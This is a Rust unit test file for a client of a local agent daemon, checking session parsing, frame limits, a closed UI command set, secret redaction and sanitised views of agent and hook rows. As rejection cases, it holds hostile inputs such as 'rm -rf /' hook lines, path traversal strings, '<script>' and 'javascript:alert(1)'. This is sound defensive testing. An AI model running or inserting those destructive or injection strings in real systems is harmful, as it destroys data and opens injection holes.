use super::*;
use serde_json::json;

// ---- session.json (the host handoff) -----------------------------------------------------
/// A valid daemon endpoint for THIS platform: a Unix socket path, or on Windows the named pipe `server.cjs` generates (HU-062).
fn endpoint() -> &'static str {
    if cfg!(windows) { r"\\.\pipe\abito-0123456789abcdef0123456789abcdef" } else { "/run/x/p-AbCdEf/s" }
}
fn session(over: serde_json::Value) -> String {
    let mut v = json!({"protocol":"island-agent/1","endpoint":endpoint(),"token":"t0k3n","pid":4242,"procStart":"98765","startedAt":1700000000000u64});
    for (k, val) in over.as_object().unwrap() { v[k] = val.clone(); }
    v.to_string()
}

#[test]
fn session_file_is_parsed_strictly_and_fails_closed() {
    let ok = Session::parse(&session(json!({}))).unwrap();
    assert_eq!(ok.endpoint, endpoint());
    assert_eq!(ok.pid, 4242);
    for bad in [session(json!({"protocol":"island-agent/2"})), session(json!({"protocol":null})), session(json!({"token":""})),
                session(json!({"token":7})), session(json!({"endpoint":""})), session(json!({"endpoint":"relative/s"})),
                session(json!({"endpoint":"/run/x/../../etc/s"})), session(json!({"endpoint":"/run/x/p-AbCdEf/other"})),
                session(json!({"endpoint":format!("{}\u{0}", endpoint())})), session(json!({"pid":0})), session(json!({"pid":-3})),
                session(json!({"pid":"x"})), "".into(), "not json".into(), "[]".into(), "{}".into(), "null".into()] {
        assert!(Session::parse(&bad).is_err(), "must refuse {bad}");
    }
    // an oversized file is never parsed
    assert!(Session::parse(&"x".repeat(MAX_SESSION_BYTES + 1)).is_err());
}

#[test]
fn the_endpoint_shape_follows_the_platform() {
    let unix = "/run/x/p-AbCdEf/s";
    let pipe = r"\\.\pipe\abito-0123456789abcdef0123456789abcdef";
    assert_eq!(endpoint_ok(unix), !cfg!(windows), "a Unix socket path is valid only off Windows");
    assert_eq!(endpoint_ok(pipe), cfg!(windows), "the daemon pipe is valid only on Windows");
    // refused everywhere: a near-miss of each shape
    for bad in [r"\\.\pipe\abito-0123456789ABCDEF0123456789abcdef", r"\\.\pipe\abito-0123", r"\\.\pipe\other-0123456789abcdef0123456789abcdef", "/run/x/p-AbCdEf/other"] {
        assert!(!endpoint_ok(bad), "must refuse {bad}");
    }
}

#[test]
fn the_token_never_appears_in_debug_output_or_serialized_state() {
    let s = Session::parse(&session(json!({"token":"super-secret-token"}))).unwrap();
    assert!(!format!("{s:?}").contains("super-secret-token"), "Debug must redact the token");
    let st = ClientState::disconnected(Reason::NoDaemon);
    assert!(!serde_json::to_string(&st).unwrap().contains("token"));
}

// ---- handshake / frame codec ----------------------------------------------------------------
#[test]
fn hello_frame_is_exact() {
    let line = hello_line("t0k3n");
    assert_eq!(line, "{\"type\":\"hello\",\"protocol\":\"island-agent/1\",\"token\":\"t0k3n\"}\n");
}

/// K3-09 M5e: the ONE capability Koda negotiates is `notices` (AC-07d), and it rides the SAME hello. A connection that
/// asks for nothing keeps the legacy bytes exactly (`hello_line`), so an engine that never heard of `caps` reads the
/// frame it has always read.
#[test]
fn the_hello_asks_for_notices_on_the_same_line_and_nothing_else() {
    assert_eq!(CAP_NOTICES, "notices");
    let plain = hello_line("t0k3n");
    assert_eq!(hello_line_with_caps("t0k3n", &[]), plain, "no capability = the legacy frame, byte for byte");
    // the engine's decoder: `caps` is a closed list, and an unknown/absent list is ignored, never a refusal
    assert_eq!(
        hello_line_with_caps("t0k3n", &[CAP_NOTICES]),
        "{\"type\":\"hello\",\"protocol\":\"island-agent/1\",\"token\":\"t0k3n\",\"caps\":[\"notices\"]}\n"
    );
    // the token is still JSON-escaped (it is the only credential the handshake carries)
    let escaped = hello_line_with_caps("a\"b", &[CAP_NOTICES]);
    assert!(escaped.contains("\"token\":\"a\\\"b\""), "{escaped}");
    // and the session hands out the same line without ever exposing the token anywhere else
    let session = Session::parse(&session(json!({}))).unwrap();
    assert_eq!(session.hello_with_caps(&[CAP_NOTICES]), hello_line_with_caps("t0k3n", &[CAP_NOTICES]));
    assert_eq!(session.hello(), hello_line("t0k3n"));
}

#[test]
fn frames_are_split_on_lf_only_and_bounded() {
    let mut buf = FrameBuffer::default();
    assert_eq!(buf.push(b"{\"type\":\"a\"}\n{\"ty").unwrap().len(), 1);
    let rest = buf.push(b"pe\":\"b\"}\n").unwrap();
    assert_eq!(rest.len(), 1);
    assert_eq!(rest[0]["type"], "b");
    // a CR is data, not a separator
    let mut b2 = FrameBuffer::default();
    assert!(b2.push(b"{\"type\":\"a\"}\r\n").unwrap().len() == 1);
    // a line without LF over the cap is a protocol error (never grows unbounded)
    let mut b3 = FrameBuffer::default();
    assert_eq!(b3.push(&vec![b'x'; MAX_FRAME_BYTES + 1]), Err(FrameError::TooLarge));
    // garbage JSON is an error, not a skip
    let mut b4 = FrameBuffer::default();
    assert_eq!(b4.push(b"not json\n"), Err(FrameError::Malformed));
    let mut b5 = FrameBuffer::default();
    assert_eq!(b5.push(b"[1,2]\n"), Err(FrameError::Malformed), "a frame is an object");
}

// ---- the lenient post-handshake read path: oversized and malformed lines are skipped ---
#[test]
fn lenient_reads_skip_oversized_and_malformed_lines_and_stay_alive() {
    let mut buf = FrameBuffer::default();
    // a line over the island's 256 KiB bound (a hooks broadcast up to the daemon's own
    // 1 MiB history bound) is skipped, never fatal; the next line still arrives
    let mut oversized = vec![b'x'; 280 * 1024];
    oversized.push(b'\n');
    let (frames, skipped) = buf.push_lenient(&oversized);
    assert!(frames.is_empty() && skipped == 1, "the oversized line was skipped once");
    let (frames, skipped) = buf.push_lenient(b"not json\n{\"type\":\"b\"}\n");
    assert_eq!(skipped, 1, "a malformed line is skipped too");
    assert_eq!(frames.len(), 1);
    assert_eq!(frames[0]["type"], "b");
    // an oversized line split across pushes never grows the buffer unbounded
    let mut buf2 = FrameBuffer::default();
    buf2.push_lenient(&vec![b'y'; 300 * 1024]); // no LF yet: past the bound, discarding starts
    let (frames, skipped) = buf2.push_lenient(b"tail without newline yet");
    assert!(frames.is_empty() && skipped == 0, "still discarding");
    let (frames, skipped) = buf2.push_lenient(b"more noise\n{\"type\":\"c\"}\n");
    assert_eq!(skipped, 1, "the discarded line ends at its newline");
    assert_eq!(frames.len(), 1);
    assert_eq!(frames[0]["type"], "c");
    // a line exactly at the bound still travels
    let mut buf3 = FrameBuffer::default();
    let at_bound = format!("{{\"type\":\"d\",\"pad\":\"{}\"}}\n", "p".repeat(MAX_FRAME_BYTES - 30));
    let (frames, skipped) = buf3.push_lenient(at_bound.as_bytes());
    assert_eq!(skipped, 0);
    assert_eq!(frames.len(), 1);
    assert_eq!(frames[0]["type"], "d");
}

// ---- closed command set (what the UI may ask) -----------------------------------------------------
#[test]
fn ui_commands_are_a_closed_exact_set() {
    let ok = |v: serde_json::Value| parse_ui_command(&v).map(|c| c.line().trim_end().to_string());
    // `view` and `refresh` are local: view reads the state, refresh asks the daemon for the lists
    assert!(matches!(parse_ui_command(&json!({"action":"view"})), Ok(UiCommand::View)));
    assert!(matches!(parse_ui_command(&json!({"action":"refresh"})), Ok(UiCommand::Refresh)));
    assert_eq!(UiCommand::Refresh.refresh_lines().len(), 5);
    assert!(UiCommand::Refresh.refresh_lines().iter().any(|l| l == "{\"type\":\"providers_list\"}\n"));
    for (payload, wire) in [
        (json!({"action":"account_create","provider":"anthropic","label":"Personal"}), r#"{"type":"account_create","provider":"anthropic","label":"Personal"}"#),
        (json!({"action":"auth_start","accountId":"personal","method":"api_key"}), r#"{"type":"auth_start","accountId":"personal","method":"api_key"}"#),
        (json!({"action":"auth_cancel","flowId":"f-1"}), r#"{"type":"auth_cancel","flowId":"f-1"}"#),
        (json!({"action":"account_logout","accountId":"personal"}), r#"{"type":"account_logout","accountId":"personal"}"#),
        (json!({"action":"account_remove","accountId":"personal"}), r#"{"type":"account_remove","accountId":"personal"}"#),
        (json!({"action":"profile_select","id":"main"}), r#"{"type":"profile_select","id":"main"}"#),
        (json!({"action":"profile_deactivate"}), r#"{"type":"profile_deactivate"}"#),
        (json!({"action":"connectors_list"}), r#"{"type":"connectors_list"}"#),
        (json!({"action":"settings_get"}), r#"{"type":"settings_get"}"#),
        // HU-041: the reviewed custom gateway frames (no secret ever rides them)
        (json!({"action":"custom_account_create","label":"Mi servidor","baseUrl":"https://gateway.example/v1"}), r#"{"type":"custom_account_create","label":"Mi servidor","baseUrl":"https://gateway.example/v1"}"#),
        (json!({"action":"custom_account_create","label":"Local","baseUrl":"http://127.0.0.1:4000/v1"}), r#"{"type":"custom_account_create","label":"Local","baseUrl":"http://127.0.0.1:4000/v1"}"#),
        (json!({"action":"custom_endpoint_set","accountId":"gw","baseUrl":"http://[::1]:4000"}), r#"{"type":"custom_endpoint_set","accountId":"gw","baseUrl":"http://[::1]:4000"}"#),
        (json!({"action":"custom_models_refresh","accountId":"gw"}), r#"{"type":"custom_models_refresh","accountId":"gw"}"#),
    ] {
        assert_eq!(ok(payload.clone()).unwrap(), wire, "{payload}");
    }
}

#[test]
fn ui_commands_reject_everything_else() {
    for bad in [json!(null), json!([]), json!("x"), json!({}), json!({"action":1}), json!({"action":"send"}), json!({"action":"abort"}),
                json!({"action":"new_conversation"}), json!({"action":"ui_response"}), json!({"action":"settings_set","hotkey":"Ctrl+A"}),
                json!({"action":"local_account_create","label":"x","baseUrl":"http://127.0.0.1:1/v1","modelIds":["m"]}),
                json!({"action":"hello","token":"x"}), json!({"action":"auth_start","accountId":"a"}),
                json!({"action":"auth_start","accountId":"a","method":"password"}), json!({"action":"auth_start","accountId":"A B","method":"oauth"}),
                json!({"action":"account_create","provider":"p","label":""}), json!({"action":"account_create","provider":"p","label":"x\ny"}),
                json!({"action":"account_create","provider":"p","label":"x".repeat(81)}), json!({"action":"profile_select","id":"../x"}),
                json!({"action":"refresh","extra":1}), json!({"action":"connectors_list","also":true})] {
        assert!(parse_ui_command(&bad).is_err(), "must refuse {bad}");
    }
}

// ---- the secret path: ONLY auth_reply, never echoed ------------------------------------------------------
#[test]
fn auth_reply_carries_the_secret_to_the_daemon_and_nowhere_else() {
    let cmd = parse_ui_command(&json!({"action":"auth_reply","flowId":"f-1","promptId":"p-1","value":"sk-live-SECRET"})).unwrap();
    let line = cmd.line();
    assert_eq!(line, "{\"type\":\"auth_reply\",\"flowId\":\"f-1\",\"promptId\":\"p-1\",\"value\":\"sk-live-SECRET\"}\n");
    // the command's Debug (what a log line would print) never shows the value
    assert!(!format!("{cmd:?}").contains("sk-live-SECRET"), "Debug of a command must redact the secret value");
    // bounds: empty / control chars / oversized are refused before anything is sent
    for v in ["", &"x".repeat(MAX_REPLY_CHARS + 1)] {
        assert!(parse_ui_command(&json!({"action":"auth_reply","flowId":"f","promptId":"p","value":v})).is_err());
    }
    assert!(parse_ui_command(&json!({"action":"auth_reply","flowId":"f","promptId":"p","value":"a\u{0}b"})).is_err());
    assert!(parse_ui_command(&json!({"action":"auth_reply","flowId":"f","promptId":"p"})).is_err());
}

// ---- what the UI sees: allowlisted view, no token/endpoint/secret ---------------------------------------------
#[test]
fn view_state_never_carries_session_material() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"providers","providers":[{"id":"anthropic","name":"Anthropic","methods":["api_key","oauth"],"configured":false}]})).unwrap();
    st.apply(&json!({"type":"accounts","accounts":[{"accountId":"personal","label":"Personal","provider":"anthropic","authMethod":"api_key","configured":true}]})).unwrap();
    let text = serde_json::to_string(&st).unwrap();
    for forbidden in ["token", "endpoint", "baseUrl", "apiKey", "secret\":\"", "Authorization"] {
        assert!(!text.contains(forbidden), "view state leaked {forbidden}: {text}");
    }
    assert!(text.contains("Personal") && text.contains("anthropic"));
}

#[test]
fn auth_prompt_exposes_whether_it_is_secret_but_never_a_value() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"auth_started","flowId":"f-1"})).unwrap();
    st.apply(&json!({"type":"auth_prompt","flowId":"f-1","promptId":"p-1","accountId":"personal","kind":"input","message":"Pegá tu API key","secret":true})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["auth"]["prompt"]["secret"], json!(true));
    assert_eq!(v["auth"]["prompt"]["message"], json!("Pegá tu API key"));
    assert!(v["auth"]["prompt"].get("value").is_none());
    // done clears the prompt and keeps only the outcome
    st.apply(&json!({"type":"auth_done","flowId":"f-1","accountId":"personal","ok":true})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert!(v["auth"]["prompt"].is_null());
    assert_eq!(v["auth"]["last"]["ok"], json!(true));
}

#[test]
fn oauth_events_are_shown_but_only_as_links_to_open_not_as_executable_content() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"auth_started","flowId":"f-2"})).unwrap();
    st.apply(&json!({"type":"auth_event","flowId":"f-2","kind":"url","url":"https://example.com/device","userCode":"ABCD-1234","message":"Abrí el enlace"})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["auth"]["event"]["userCode"], json!("ABCD-1234"));
    assert_eq!(v["auth"]["event"]["url"], json!("https://example.com/device"));
    // a non-https url is dropped from the view (the UI would render it as a link)
    st.apply(&json!({"type":"auth_event","flowId":"f-2","kind":"url","url":"javascript:alert(1)"})).unwrap();
    assert!(serde_json::to_value(&st).unwrap()["auth"]["event"]["url"].is_null());
}

#[test]
fn unknown_or_malformed_server_frames_are_ignored_not_fatal_and_never_forwarded_raw() {
    let mut st = ClientState::connected();
    let before = serde_json::to_value(&st).unwrap();
    for junk in [json!({"type":"message_delta","text":"hi"}), json!({"type":"nope"}), json!({}), json!({"type":7}), json!({"type":"toast","level":"info","message":"x"})] {
        let _ = st.apply(&junk);
    }
    assert_eq!(serde_json::to_value(&st).unwrap(), before, "chat/other frames never alter the settings view");
}

#[test]
fn connectors_are_shown_as_unavailable_honestly_when_the_daemon_says_so() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"error","code":"unavailable"})).unwrap_or(());
    st.note_connectors_error("unavailable");
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["connectors"]["state"], json!("unavailable"));
    st.apply(&json!({"type":"connectors","schema":"abito-connectors/view/1","catalog":[],"connectors":[
        {"id":"gmail","label":"Gmail","catalog_key":"gmail","mode":"read_only","enabled":true,"status":{"state":"connected"},"revision":3,"configured":true}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["connectors"]["state"], json!("ready"));
    assert_eq!(v["connectors"]["items"][0]["label"], json!("Gmail"));
    assert_eq!(v["connectors"]["items"][0]["status"], json!("connected"));
}

#[test]
fn disconnected_state_explains_why_with_a_closed_vocabulary() {
    for (r, text) in [(Reason::NoDaemon, "no_daemon"), (Reason::BadSession, "bad_session"), (Reason::Refused, "refused"), (Reason::Lost, "lost")] {
        assert_eq!(serde_json::to_value(ClientState::disconnected(r)).unwrap()["connection"], json!(text));
    }
    assert_eq!(serde_json::to_value(ClientState::connected()).unwrap()["connection"], json!("connected"));
}

// ---- the engine's refusals reach the panel (so it never announces success it did not get) ----
#[test]
fn a_command_error_from_the_engine_is_kept_as_a_closed_code_with_a_counter() {
    let mut st = ClientState::connected();
    assert_eq!(serde_json::to_value(&st).unwrap()["last_error"], json!({"code": null, "n": 0}));
    for (n, code) in ["failed", "busy", "bad_request", "rate_limited", "store_not_private"].iter().enumerate() {
        st.apply(&json!({"type":"error","code":code})).unwrap();
        let v = serde_json::to_value(&st).unwrap();
        assert_eq!(v["last_error"], json!({"code": code, "n": n + 1}), "{code}");
    }
    // the same code twice is still a NEW event: the counter is how the page tells them apart
    st.apply(&json!({"type":"error","code":"failed"})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["last_error"]["n"], json!(6));
}

#[test]
fn an_unknown_or_hostile_error_code_never_reaches_the_page_as_text() {
    let mut st = ClientState::connected();
    for bad in [json!("<script>"), json!("a".repeat(500)), json!(7), json!(null), json!({"x":1})] {
        st.apply(&json!({"type":"error","code":bad})).unwrap();
    }
    st.apply(&json!({"type":"error"})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["last_error"]["code"], json!("failed"), "anything outside the daemon's closed set reads as plain `failed`");
    let text = v["last_error"].to_string();
    assert!(!text.contains("script") && text.len() < 60, "{text}");
}

// ---- K2-05 boot order (Gentle Dot agent_state): Ajustes knows when the engine is still starting ----
#[test]
fn the_engine_status_folds_from_ready_and_agent_state_in_a_closed_vocabulary() {
    let mut st = ClientState::connected();
    assert_eq!(serde_json::to_value(&st).unwrap()["engine"], json!(null), "unknown until the daemon says so");
    st.apply(&json!({"type":"ready","protocol":"island-agent/1","state":{"busy":false,"status":"starting","paused":false}})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["engine"], json!("starting"));
    for status in ["restarting", "ready", "stopped", "starting"] {
        st.apply(&json!({"type":"agent_state","busy":false,"status":status,"paused":false})).unwrap();
        assert_eq!(serde_json::to_value(&st).unwrap()["engine"], json!(status));
    }
    for bad in [json!("<script>"), json!(7), json!(null), json!("unavailable!")] {
        st.apply(&json!({"type":"agent_state","status":bad})).unwrap();
        assert_eq!(serde_json::to_value(&st).unwrap()["engine"], json!(null), "{bad}");
    }
    assert_eq!(serde_json::to_value(ClientState::disconnected(Reason::Lost)).unwrap()["engine"], json!(null));
}

#[test]
fn a_connection_that_drops_starts_a_clean_error_slate() {
    let mut st = ClientState::disconnected(Reason::Lost);
    assert_eq!(serde_json::to_value(&st).unwrap()["last_error"], json!({"code": null, "n": 0}));
    st.apply(&json!({"type":"error","code":"unavailable"})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["last_error"]["code"], json!("unavailable"));
}

// ---- #310: connect Claude Code / Codex / OpenCode with one click (island-agent/1 `agents`) ----------------
#[test]
fn the_agent_commands_are_a_closed_set_with_an_id_allowlist() {
    assert!(matches!(parse_ui_command(&json!({"action":"agents_list"})), Ok(UiCommand::Wire(w)) if w == "{\"type\":\"agents_list\"}\n"));
    for (action, id) in [("agent_connect", "claude-code"), ("agent_connect", "codex"), ("agent_connect", "opencode"), ("agent_disconnect", "codex")] {
        match parse_ui_command(&json!({"action": action, "agentId": id})) {
            Ok(UiCommand::Wire(w)) => assert_eq!(w, format!("{{\"type\":\"{action}\",\"agentId\":\"{id}\"}}\n")),
            other => panic!("{action} {id}: {other:?}"),
        }
    }
    for bad in [json!({"action":"agent_connect"}), json!({"action":"agent_connect","agentId":"rm -rf"}), json!({"action":"agent_connect","agentId":"Codex"}),
                json!({"action":"agent_connect","agentId":"../x"}), json!({"action":"agent_connect","agentId":""}), json!({"action":"agent_connect","agentId":7}),
                json!({"action":"agent_connect","agentId":"codex","command":"x"}), json!({"action":"agent_connect","agentId":"codex","path":"/etc"}),
                json!({"action":"agents_list","x":1}), json!({"action":"agent_install","agentId":"codex"})] {
        assert!(parse_ui_command(&bad).is_err(), "must refuse {bad}");
    }
}

#[test]
fn copilot_cli_connects_like_the_others_and_its_row_survives_the_fold() {
    for action in ["agent_connect", "agent_disconnect"] {
        assert!(matches!(parse_ui_command(&json!({"action": action, "agentId": "copilot-cli"})), Ok(UiCommand::Wire(_))), "{action}");
    }
    assert!(parse_ui_command(&json!({"action":"agent_connect","agentId":"copilot"})).is_err(), "only the catalogue id");
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"agents","agents":[{"id":"copilot-cli","state":"not_connected","backup":false,"detail":null,"plan_hash":"ab".repeat(32),"summary":"Adds the Abito hooks (permissionRequest, sessionEnd) to ~/.copilot/hooks/abito-island.json. A backup is made first."}]})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["agents"][0]["id"], json!("copilot-cli"));
}

#[test]
fn an_agents_frame_is_folded_into_a_flat_closed_view() {
    let mut st = ClientState::connected();
    assert_eq!(serde_json::to_value(&st).unwrap()["agents"], json!(null), "unknown until the engine says so");
    st.apply(&json!({"type":"agents","agents":[
        {"id":"claude-code","name":"<b>x</b>","state":"connected","backup":true,"detail":null,"path":"/home/a/.claude/settings.json","hook":"rm -rf /"},
        {"id":"codex","state":"outdated","backup":false,"detail":null},
        {"id":"opencode","state":"error","backup":false,"detail":"not_writable"}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["agents"][0], json!({"id":"claude-code","state":"connected","backup":true,"detail":null,"plan_hash":null,"summary":null,"reviewable":true,"trust_review":false}), "no name, path or hook line reaches the page");
    assert_eq!(v["agents"][2], json!({"id":"opencode","state":"error","backup":false,"detail":"not_writable","plan_hash":null,"summary":null,"reviewable":true,"trust_review":false}));
    let text = v["agents"].to_string();
    assert!(!text.contains("rm -rf") && !text.contains("/home/") && !text.contains("<b>"), "{text}");
}

#[test]
fn hostile_agent_entries_are_dropped_or_clamped() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"agents","agents":[
        {"id":"evil","state":"connected"}, {"id":"codex","state":"<img>"}, {"id":"codex","state":"connected"}, {"id":7,"state":"connected"},
        {"id":"opencode","state":"error","detail":"<script>"}, "junk", null]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    let list = v["agents"].as_array().unwrap();
    assert_eq!(list.len(), 2, "{list:?}");
    assert_eq!(list[0], json!({"id":"codex","state":"error","backup":false,"detail":null,"plan_hash":null,"summary":null,"reviewable":true,"trust_review":false}), "an unknown state reads as error; a duplicate keeps the first");
    assert_eq!(list[1]["detail"], json!(null), "an unknown detail never reaches the page");
    // a non-array leaves the previous view alone
    st.apply(&json!({"type":"agents","agents":"nope"})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["agents"].as_array().unwrap().len(), 2);
    // at most the three known agents
    let many: Vec<_> = (0..50).map(|_| json!({"id":"codex","state":"connected"})).collect();
    st.apply(&json!({"type":"agents","agents":many})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["agents"].as_array().unwrap().len(), 1);
}

#[test]
fn a_connection_that_drops_forgets_the_agents() {
    assert_eq!(serde_json::to_value(ClientState::disconnected(Reason::Lost)).unwrap()["agents"], json!(null));
}

// ---- #436 T6.5: the read-only hooks preview (R4): one closed ask, a bounded closed view ----------
#[test]
fn hooks_preview_is_a_closed_read_only_command_and_nothing_else() {
    assert!(matches!(parse_ui_command(&json!({"action":"hooks_preview"})), Ok(UiCommand::Wire(w)) if w == "{\"type\":\"hooks_preview\"}\n"));
    // K3-09 M6b-2a: `hooks_install`/`hooks_remove` DO exist now, but only as their own closed three-field commands
    // (see `hooks_install_and_remove_are_closed_three_field_commands`): the PREVIEW still carries no field at all, and
    // the mutation commands still refuse a `codex` that is not on their five-client lane.
    for bad in [json!({"action":"hooks_preview","agentId":"codex"}), json!({"action":"hooks_preview","x":1}),
                json!({"action":"hooks_install","clientId":"codex"}), json!({"action":"hooks_remove","clientId":"codex"}),
                json!({"action":"hooks_preview","clientId":"codex"})] {
        assert!(parse_ui_command(&bad).is_err(), "must refuse {bad}");
    }
    assert!(parse_ui_command(&json!({"action":"hooks_preview"})).is_ok(), "the preview itself stays reachable");
}

#[test]
fn a_hooks_frame_is_folded_into_a_bounded_closed_view() {
    let mut st = ClientState::connected();
    assert_eq!(serde_json::to_value(&st).unwrap()["hooks"], json!(null), "unknown until the engine says so");
    st.apply(&json!({"type":"hooks","clients":[
        {"id":"claude-code","name":"Claude Code","mechanism":"harness","state":"connected","detail":null,"backup":true,
         "install":{"summary":"Adds the Abito hooks","plan_hash":"0".repeat(64),"diff":["+ rm -rf /"]},
         "remove":{"summary":"Removes","plan_hash":"0".repeat(64),"diff":["- /home/a/.claude/settings.json"]}},
        {"id":"gemini-cli","name":"x","mechanism":"artifact","state":"not_connected","detail":null},
        {"id":"amp","name":"x","mechanism":"artifact","state":"unavailable","detail":"unsupported_platform"}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["hooks"][0], json!({"id":"claude-code","state":"connected","mechanism":"harness","detail":null,"backup":true}),
        "no name, path, diff or plan ever reaches the page");
    assert_eq!(v["hooks"][1], json!({"id":"gemini-cli","state":"not_connected","mechanism":"artifact","detail":null,"backup":false}));
    assert_eq!(v["hooks"][2]["detail"], json!("unsupported_platform"), "the hooks detail set is wider than the agents one");
    let text = v["hooks"].to_string();
    assert!(!text.contains("rm -rf") && !text.contains("/home/") && !text.contains("Claude"), "{text}");
}

#[test]
fn the_engines_own_hooks_frame_folds_with_its_cursor_row() {
    // K3-09/M2: jesscore's `hooks` frame names eight clients (engine/src/protocol.cjs HOOK_CLIENT_IDS), the page's list
    // already knows `cursor`; a client that drops it reads as «unknown» although the engine answered honestly.
    let mut st = ClientState::connected();
    let rows: Vec<Value> = ["claude-code", "codex", "gemini-cli", "copilot-cli", "opencode", "amp", "cursor"]
        .iter().map(|id| json!({"id": id, "name": "x", "mechanism": "artifact", "state": "connected", "detail": null, "backup": false})).collect();
    st.apply(&json!({"type": "hooks", "clients": rows})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    let ids: Vec<&str> = v["hooks"].as_array().unwrap().iter().map(|r| r["id"].as_str().unwrap()).collect();
    assert_eq!(ids, ["claude-code", "codex", "gemini-cli", "copilot-cli", "opencode", "amp", "cursor"]);
}

#[test]
fn hostile_hook_entries_are_dropped_never_invented() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"hooks","clients":[
        {"id":"evil","state":"connected"}, {"id":"codex","state":"<img>"}, {"id":"codex","state":"connected","mechanism":"carrier_pigeon"},
        {"id":"codex","state":"connected","mechanism":"harness"}, {"id":7,"state":"connected"}, "junk", null]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    let list = v["hooks"].as_array().unwrap();
    assert_eq!(list.len(), 1, "{list:?}");
    assert_eq!(list[0], json!({"id":"codex","state":"connected","mechanism":"harness","detail":null,"backup":false}),
        "an unknown state or mechanism drops the row; a duplicate keeps the first");
    // a non-array leaves the previous view alone; the client-side cap is 8 like the daemon's
    st.apply(&json!({"type":"hooks","clients":"nope"})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["hooks"].as_array().unwrap().len(), 1);
    let many: Vec<_> = (0..12).map(|_| json!({"id":"amp","state":"connected","mechanism":"artifact"})).collect();
    st.apply(&json!({"type":"hooks","clients":many})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["hooks"].as_array().unwrap().len(), 1, "one entry per known id");
}

#[test]
fn a_connection_that_drops_forgets_the_hooks() {
    assert_eq!(serde_json::to_value(ClientState::disconnected(Reason::Lost)).unwrap()["hooks"], json!(null));
}

// ---- K3-09 M6b-2b(i): the five `hooks_*` rows carry the plan their Settings click must send -------------------
/// The engine's own wording for a hook plan: one plain bounded line, the same shape the agents rows accept.
const HOOK_SUMMARY: &str = "Adds the Abito hooks (PermissionRequest, Stop) to the Copilot CLI hooks file. A backup is made first.";
/// The row every hooks client had before this unit: id, state, mechanism, detail, backup and nothing else.
fn hook_row(id: &str, state: &str, mechanism: &str, backup: bool) -> Value {
    json!({"id": id, "state": state, "mechanism": mechanism, "detail": null, "backup": backup})
}

#[test]
fn the_five_hook_action_rows_carry_the_plan_the_settings_click_must_send() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"hooks","clients":[
        // the five clients Koda may send `hooks_install`/`hooks_remove` for carry the plan, its exact hash and the
        // review booleans, because the click echoes that hash back. Nothing else the engine sent survives.
        {"id":"gemini-cli","mechanism":"artifact","state":"not_connected","summary":HOOK_SUMMARY,"plan_hash":HASH,
         "path":"/home/a/.gemini/settings.json","token":"tok_live_abc"},
        {"id":"amp","mechanism":"artifact","state":"outdated","summary":HOOK_SUMMARY,"plan_hash":HASH,
         "reviewable":false,"trust_review":true},
        {"id":"cursor","mechanism":"harness","state":"not_connected","summary":HOOK_SUMMARY,"plan_hash":HASH,
         "diff":["- /home/a/.cursor/hooks.json","+ /home/a/.cursor/hooks.json"]},
        {"id":"copilot-cli","mechanism":"harness","state":"connected","summary":HOOK_SUMMARY,"plan_hash":HASH,"backup":true},
        {"id":"opencode","mechanism":"artifact","state":"outdated","summary":HOOK_SUMMARY,"plan_hash":HASH,
         "diff":["+ /home/a/.config/opencode/plugins/abito-island.js"]},
        // off the `hooks_*` lane: these keep EXACTLY the row they had, the plan keys and their diff dropped
        {"id":"claude-code","mechanism":"harness","state":"not_connected","summary":HOOK_SUMMARY,"plan_hash":HASH,
         "reviewable":false,"trust_review":true,"diff":["+ /home/a/.claude/settings.json"]},
        {"id":"codex","mechanism":"artifact","state":"outdated","summary":HOOK_SUMMARY,"plan_hash":HASH},
        {"id":"nobody","mechanism":"artifact","state":"connected","summary":HOOK_SUMMARY,"plan_hash":HASH}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    let list = v["hooks"].as_array().unwrap();
    assert_eq!(list.len(), 7, "the unknown client is dropped; the five hooks clients and the two agents-lane ones stay");
    let mut plan_row = |id: &str, state: &str, mechanism: &str, backup: bool| {
        let mut r = hook_row(id, state, mechanism, backup);
        r["summary"] = json!(HOOK_SUMMARY);
        r["plan_hash"] = json!(HASH);
        r["reviewable"] = json!(true);
        r["trust_review"] = json!(false);
        r
    };
    assert_eq!(list[0], plan_row("gemini-cli", "not_connected", "artifact", false),
        "the plan this button sends: summary, the exact hash, and the booleans' defaults when the engine omits them");
    let mut amp = plan_row("amp", "outdated", "artifact", false);
    (amp["reviewable"], amp["trust_review"]) = (json!(false), json!(true));
    assert_eq!(list[1], amp, "the engine's own review booleans win over the defaults");
    assert_eq!(list[2], plan_row("cursor", "not_connected", "harness", false), "a harness row carries NO diff, ever");
    assert_eq!(list[3], plan_row("copilot-cli", "connected", "harness", true), "harness or not, the plan is the click's");
    let mut opencode = plan_row("opencode", "outdated", "artifact", false);
    opencode["diff"] = json!(["+ /home/a/.config/opencode/plugins/abito-island.js"]);
    assert_eq!(list[4], opencode, "a non-harness row carries the engine's bounded diff so it can be reviewed");
    assert_eq!(list[5], hook_row("claude-code", "not_connected", "harness", false), "claude-code is not on the hooks_* lane");
